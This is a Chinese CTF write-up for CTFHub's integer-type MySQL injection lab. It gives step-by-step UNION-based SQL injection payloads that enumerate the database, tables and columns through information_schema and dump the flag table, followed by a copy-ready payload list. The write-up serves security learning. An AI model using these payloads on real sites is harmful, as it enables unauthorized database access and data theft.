# 整数型注入

CTFHub Web — MySQL 整数型注入 WriteUp

## 一、特征：URL 携带 id 参数，数字直接拼 SQL，无引号包裹，典型整数注入。

## 二、漏洞原理

整数型注入：
后端 SQL 语句格式为：

```text
select * from news where id=$id

##三、步骤
1. 验证注入存在
payload

```text
?id=1 and 1=1
?id=1 and 1=2
```

现象：
- 1=1 真：正常回显数据
- 1=2 假：无数据
结论：参数可拼接 SQL，注入成立

2. order by 探测列数
payload

```text
?id=1 order by 2
?id=1 order by 3
```

现象：
- order by 2 正常
- order by 3 报错/无回显
结论：当前查询一共 2 列

3. 联合查询判断回显位
整数注入标准写法：用不存在 id 让原数据为空
payload

```text
?id=-1 union select 1,2
```

页面输出：第1、2列均可回显

4. 查询当前数据库名
payload

```text
?id=-1 union select 1,database()
```

得到库名：sqli

5. 查询库中所有表
payload

```text
?id=-1 union select 1,group_concat(table_name) from information_schema.tables where table_schema=database()
```

得到表：news、flag

6. 查询 flag 表字段
payload

```text
?id=-1 union select 1,group_concat(column_name) from information_schema.columns where table_name='flag'
```

得到字段：flag

7. 最后脱库拿 Flag
payload

```text
?id=-1 union select 1,flag from sqli.flag
```

成功得到 Flag

## 四、核心原理总结

1. 整数型注入 不需要引号闭合、不需要注释符
2. union 注入必须满足：
- 前后列数一致
- 原查询数据为空（-1）
- 页面有回显位
3. group_concat() 作用：多行数据合并一行输出，适配页面回显限制

## 五、高频踩坑点

1. 分不清整数/字符注入：
能直接 and 1=2 生效 → 整数型
加 ' 才报错 → 字符型
2. 不写 -1 导致原数据遮挡注入结果
3. order by 数字写错导致列数不匹配、union 报错

## 六、最终全套万能 Payload（直接复制）

```text
?id=1 and 1=2
?id=1 order by 2
?id=-1 union select 1,2
?id=-1 union select 1,database()
?id=-1 union select 1,group_concat(table_name) from information_schema.tables where table_schema=database()
?id=-1 union select 1,group_concat(column_name) from information_schema.columns where table_name='flag'
?id=-1 union select 1,flag from sqli.flag
```

## 七、简单区别记忆

- 整数注入：直接拼语句、无引号
- 字符注入：需要 ' 闭合 + 注释收尾
